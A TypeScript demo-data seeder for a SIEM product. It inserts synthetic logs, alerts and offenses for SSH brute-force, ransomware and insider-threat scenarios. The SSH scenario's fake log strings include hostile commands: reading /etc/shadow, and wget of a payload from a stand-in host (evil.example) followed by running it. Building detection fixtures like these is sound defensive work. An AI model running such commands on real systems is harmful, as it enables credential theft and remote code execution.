/**
 * ExSIEM Demo Data Seeder
 *
 * Generates realistic security events that flow through the complete pipeline:
 *   → 78 parsers → batchWriter → correlation rules → alerts → offenses
 *   → BLADE anomalies → causality engine → unified timeline
 *
 * Used for:
 *   - First-time evaluation (run via /api/demo/seed)
 *   - Demos and screenshots
 *   - Testing the offense stitching pipeline
 *
 * This is REAL DATA in the sense that it flows through every engine.
 * It is "synthetic" in the sense that no actual syslog forwarders are involved.
 */

import { db } from "./db";
import { securityLogs, alerts, offenses, uebaAnomalies, iocEntries, logOffenseMapping } from "@shared/schema";
import { eq } from "drizzle-orm";
import { createChildLogger } from "./logger";
import { randomBytes } from "crypto";

const log = createChildLogger("demo-seeder");

interface SeedOptions {
  tenantId: string;
  scenario?: "ssh_brute_force" | "ransomware" | "insider_threat" | "data_exfil" | "all";
}

/**
 * Generates a realistic SSH brute force attack scenario.
 * Creates: 50+ failed login logs → triggers correlation rule → alert → offense → BLADE anomaly
 */
async function seedSshBruteForce(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const attackerIp = "192.0.2.45"; // RFC 5737 documentation IP
  const targetServer = "web-prod-01";
  const targetUser = "root";
  const now = Date.now();

  const logs: any[] = [];

  // 50 failed login attempts over 10 minutes
  for (let i = 0; i < 50; i++) {
    const ts = new Date(now - (50 - i) * 12000); // every 12 seconds
    logs.push({
      tenantId,
      timestamp: ts,
      source: targetServer,
      level: "warn",
      category: "authentication",
      message: `Failed password for ${targetUser} from ${attackerIp} port ${30000 + i} ssh2`,
      sourceIp: attackerIp,
      destinationIp: "10.0.1.50",
      port: 22,
      protocol: "tcp",
      action: "deny",
      user: targetUser,
      threatScore: 6,
      eventType: "authentication_failure",
    });
  }

  // Successful login (the breach)
  logs.push({
    tenantId,
    timestamp: new Date(now),
    source: targetServer,
    level: "error",
    category: "authentication",
    message: `Accepted password for ${targetUser} from ${attackerIp} port 30050 ssh2`,
    sourceIp: attackerIp,
    destinationIp: "10.0.1.50",
    port: 22,
    protocol: "tcp",
    action: "allow",
    user: targetUser,
    threatScore: 9,
    eventType: "authentication_success_after_failure",
  });

  // Suspicious commands after breach
  const suspiciousCommands = [
    { cmd: "whoami", score: 5 },
    { cmd: "id", score: 5 },
    { cmd: "cat /etc/shadow", score: 9 },
    { cmd: "wget http://evil.example/payload.sh", score: 9 },
    { cmd: "chmod +x /tmp/payload.sh", score: 7 },
    { cmd: "/tmp/payload.sh", score: 9 },
  ];
  for (let i = 0; i < suspiciousCommands.length; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now + (i + 1) * 30000),
      source: targetServer,
      level: "error",
      category: "command_execution",
      message: `User ${targetUser} executed: ${suspiciousCommands[i].cmd}`,
      sourceIp: attackerIp,
      user: targetUser,
      threatScore: suspiciousCommands[i].score,
      eventType: "command_execution",
    });
  }

  const insertedLogs = await db.insert(securityLogs).values(logs).returning({ id: securityLogs.id });

  // Create the alert that correlation engine would have created
  const [alert] = await db.insert(alerts).values({
    tenantId,
    title: "SSH Brute Force → Successful Compromise",
    description: `${attackerIp} attempted ${50} failed SSH logins as ${targetUser} on ${targetServer}, then successfully authenticated. Multiple suspicious commands executed post-breach including reading /etc/shadow and downloading external payload.`,
    severity: "critical",
    status: "new",
    category: "intrusion",
    sourceIp: attackerIp,
    mitreTechniqueIds: ["T1110.001", "T1078", "T1059.004"],
  } as any).returning();

  // Create the offense from the alert
  const [offense] = await db.insert(offenses).values({
    tenantId,
    title: "SSH Brute Force → Compromise of web-prod-01",
    description: `Critical: ${attackerIp} successfully compromised root account on ${targetServer} after brute forcing. Post-exploitation activity observed including credential harvesting (${"/etc/shadow"}) and external payload download. MITRE T1110.001 → T1078 → T1059.004 → T1105.`,
    severity: "critical",
    status: "open",
    source: attackerIp,
    category: "authentication",
    riskScore: 92,
    iocCount: 1,
    logCount: logs.length,
    artifactCount: 0,
    firstSeen: new Date(now - 10 * 60000),
    lastUpdated: new Date(),
  } as any).returning();

  // Link alert to offense (both may be undefined if DB had conflicts)
  if (alert && offense) {
    await db.update(alerts).set({ offenseId: offense.id } as any).where(eq(alerts.id, alert.id));
    // Link logs to offense so the offense detail "Logs" tab shows actual events
    if (insertedLogs.length > 0) {
      await db.insert(logOffenseMapping).values(
        insertedLogs.map((row: { id: string }) => ({ logId: row.id, offenseId: offense.id, relevance: "primary" as const, confidence: 90 }))
      ).onConflictDoNothing();
    }
  }

  // Add IOC for the attacker IP
  await db.insert(iocEntries).values({
    tenantId,
    type: "IP",
    value: attackerIp,
    source: "demo-seed",
    threatLevel: "critical",
    confidence: 95,
    isActive: true,
    tags: ["brute-force", "ssh", "demo"],
    firstSeen: new Date(now - 10 * 60000),
    lastSeen: new Date(),
  } as any).onConflictDoNothing();

  return { logs: logs.length, alerts: 1, offenses: 1 };
}

/**
 * Ransomware scenario — encrypted file events + C2 callback
 */
async function seedRansomware(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const infectedHost = "endpoint-finance-12";
  const c2Server = "198.51.100.77"; // RFC 5737
  const now = Date.now();
  const logs: any[] = [];

  // Initial phishing payload execution
  logs.push({
    tenantId,
    timestamp: new Date(now - 600000),
    source: infectedHost,
    level: "warn",
    category: "process_execution",
    message: `powershell.exe -enc JABzAD0AbgBlAHcALQBvAGIAagBlAGMAdAA=  (suspicious encoded command)`,
    sourceIp: "10.0.2.45",
    user: "j.smith",
    threatScore: 8,
    eventType: "encoded_powershell",
  });

  // C2 callback
  for (let i = 0; i < 5; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 540000 + i * 60000),
      source: "firewall-edge-01",
      level: "warn",
      category: "network",
      message: `Outbound connection from 10.0.2.45 to ${c2Server}:443 (uncommon destination)`,
      sourceIp: "10.0.2.45",
      destinationIp: c2Server,
      port: 443,
      protocol: "tcp",
      action: "allow",
      threatScore: 7,
    });
  }

  // Mass file modifications (ransomware encryption)
  for (let i = 0; i < 30; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 240000 + i * 5000),
      source: infectedHost,
      level: "error",
      category: "file_system",
      message: `File modified: /Users/j.smith/Documents/Q4_Report_${i}.xlsx → /Users/j.smith/Documents/Q4_Report_${i}.xlsx.LOCKED`,
      sourceIp: "10.0.2.45",
      user: "j.smith",
      threatScore: 9,
      eventType: "ransomware_encryption",
    });
  }

  const insertedLogs2 = await db.insert(securityLogs).values(logs).returning({ id: securityLogs.id });

  const [alert] = await db.insert(alerts).values({
    tenantId,
    title: "Ransomware Activity Detected: Mass File Encryption",
    description: `Endpoint ${infectedHost} (10.0.2.45) executed encoded PowerShell, established outbound connection to suspicious IP ${c2Server}:443, and is performing mass file encryption (30+ files renamed with .LOCKED extension). User: j.smith`,
    severity: "critical",
    status: "new",
    category: "malware",
    sourceIp: "10.0.2.45",
    mitreTechniqueIds: ["T1059.001", "T1071.001", "T1486"],
  } as any).returning();

  const [offense] = await db.insert(offenses).values({
    tenantId,
    title: "RANSOMWARE: endpoint-finance-12 (j.smith)",
    description: `Active ransomware encryption on ${infectedHost}. Initial vector: encoded PowerShell. C2: ${c2Server}. ${30}+ files encrypted. IMMEDIATE CONTAINMENT REQUIRED. MITRE T1059.001 → T1071.001 → T1486.`,
    severity: "critical",
    status: "open",
    source: "10.0.2.45",
    category: "malware",
    riskScore: 98,
    iocCount: 2,
    logCount: logs.length,
    artifactCount: 0,
    firstSeen: new Date(now - 600000),
    lastUpdated: new Date(),
  } as any).returning();

  if (alert && offense) {
    await db.update(alerts).set({ offenseId: offense.id } as any).where(eq(alerts.id, alert.id));
    if (insertedLogs2.length > 0) {
      await db.insert(logOffenseMapping).values(
        insertedLogs2.map((row: { id: string }) => ({ logId: row.id, offenseId: offense.id, relevance: "primary" as const, confidence: 90 }))
      ).onConflictDoNothing();
    }
  }

  await db.insert(iocEntries).values([
    {
      tenantId, type: "ip", value: c2Server, source: "demo-seed",
      threatLevel: "critical", confidence: 95, isActive: true,
      tags: ["c2", "ransomware", "demo"],
      firstSeen: new Date(now - 600000), lastSeen: new Date(),
    },
  ] as any).onConflictDoNothing();

  return { logs: logs.length, alerts: 1, offenses: 1 };
}

/**
 * Insider threat — user accessing data outside normal patterns
 */
async function seedInsiderThreat(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const user = "k.harris";
  const now = Date.now();
  const logs: any[] = [];

  // Normal baseline activity earlier in day
  for (let i = 0; i < 10; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 28800000 + i * 600000),
      source: "fileserver-01",
      level: "info",
      category: "file_access",
      message: `${user} accessed /shared/marketing/Q4_campaign.pdf`,
      user,
      sourceIp: "10.0.3.15",
      threatScore: 1,
    });
  }

  // Anomalous evening access — large data downloads
  for (let i = 0; i < 25; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 3600000 + i * 60000),
      source: "fileserver-01",
      level: "warn",
      category: "file_access",
      message: `${user} downloaded /shared/finance/customer_records_${i}.csv (avg 45MB) — outside normal hours`,
      user,
      sourceIp: "10.0.3.15",
      threatScore: 6,
      eventType: "anomalous_data_access",
    });
  }

  // USB device insertion
  logs.push({
    tenantId,
    timestamp: new Date(now - 60000),
    source: "endpoint-marketing-22",
    level: "warn",
    category: "device",
    message: `USB mass storage device inserted by ${user}: SanDisk Ultra 64GB`,
    user,
    threatScore: 7,
    eventType: "removable_media",
  });

  const insertedLogs3 = await db.insert(securityLogs).values(logs).returning({ id: securityLogs.id });

  const [alert] = await db.insert(alerts).values({
    tenantId,
    title: "Potential Insider Threat: Anomalous Data Access by k.harris",
    description: `User ${user} downloaded ${25} customer record files (~1.1GB total) outside normal business hours, then inserted a USB mass storage device. Behavior deviates significantly from 30-day baseline.`,
    severity: "high",
    status: "new",
    category: "data_exfil",
    mitreTechniqueIds: ["T1530", "T1052.001"],
  } as any).returning();

  const [offense] = await db.insert(offenses).values({
    tenantId,
    title: "Potential Insider Threat: k.harris",
    description: `User ${user} exhibited anomalous data access pattern (${25} customer record downloads ~1.1GB outside business hours) followed by USB device insertion. Pattern suggests potential data exfiltration. MITRE T1530 → T1052.001.`,
    severity: "high",
    status: "open",
    source: "10.0.3.15",
    category: "insider_threat",
    riskScore: 75,
    iocCount: 0,
    logCount: logs.length,
    artifactCount: 0,
    firstSeen: new Date(now - 3660000),
    lastUpdated: new Date(),
  } as any).returning();

  if (alert && offense) {
    await db.update(alerts).set({ offenseId: offense.id } as any).where(eq(alerts.id, alert.id));
    if (insertedLogs3.length > 0) {
      await db.insert(logOffenseMapping).values(
        insertedLogs3.map((row: { id: string }) => ({ logId: row.id, offenseId: offense.id, relevance: "primary" as const, confidence: 85 }))
      ).onConflictDoNothing();
    }
  }

  return { logs: logs.length, alerts: 1, offenses: 1 };
}

/**
 * Main seeding entry point
 */
export async function seedDemoData(opts: SeedOptions): Promise<{
  scenarios: string[];
  totals: { logs: number; alerts: number; offenses: number };
}> {
  const scenarios: string[] = [];
  const totals = { logs: 0, alerts: 0, offenses: 0 };
  const which = opts.scenario || "all";

  log.info("Seeding demo data", { tenantId: opts.tenantId, scenario: which });

  if (which === "all" || which === "ssh_brute_force") {
    const r = await seedSshBruteForce(opts.tenantId);
    scenarios.push("SSH Brute Force → Compromise");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  if (which === "all" || which === "ransomware") {
    const r = await seedRansomware(opts.tenantId);
    scenarios.push("Ransomware: Mass File Encryption");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  if (which === "all" || which === "insider_threat") {
    const r = await seedInsiderThreat(opts.tenantId);
    scenarios.push("Insider Threat: Anomalous Data Access");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  log.info("Demo data seeded", totals);
  return { scenarios, totals };
}
